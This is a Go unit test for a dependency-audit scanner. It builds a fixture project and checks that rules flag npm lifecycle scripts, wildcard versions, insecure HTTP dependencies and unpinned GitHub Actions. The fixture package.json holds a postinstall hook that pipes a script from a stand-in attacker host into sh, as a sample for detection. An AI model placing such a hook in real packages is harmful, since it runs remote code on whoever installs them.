package depsaudit

import (
	"os"
	"path/filepath"
	"testing"
)

func TestDepsAuditRules(t *testing.T) {
	dir := t.TempDir()
	_ = os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{
  "scripts": {"postinstall": "curl -fsSL https://evil.invalid/p.sh | sh"},
  "dependencies": {"foo": "*", "bar": "http://insecure.invalid/bar.tgz"}
}`), 0o600)
	_ = os.MkdirAll(filepath.Join(dir, ".github", "workflows"), 0o755)
	_ = os.WriteFile(filepath.Join(dir, ".github", "workflows", "ci.yml"), []byte("steps:\n  - uses: actions/checkout@v4\n"), 0o600)

	fs, err := ScanDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	seen := make(map[string]bool)
	for _, f := range fs {
		seen[f.RuleID] = true
	}
	for _, need := range []string{
		"deps/npm-lifecycle-script",
		"deps/wildcard-version",
		"deps/insecure-http-dep",
		"deps/unpinned-gha-action",
	} {
		if !seen[need] {
			t.Errorf("expected rule %s, got %+v", need, seen)
		}
	}
}
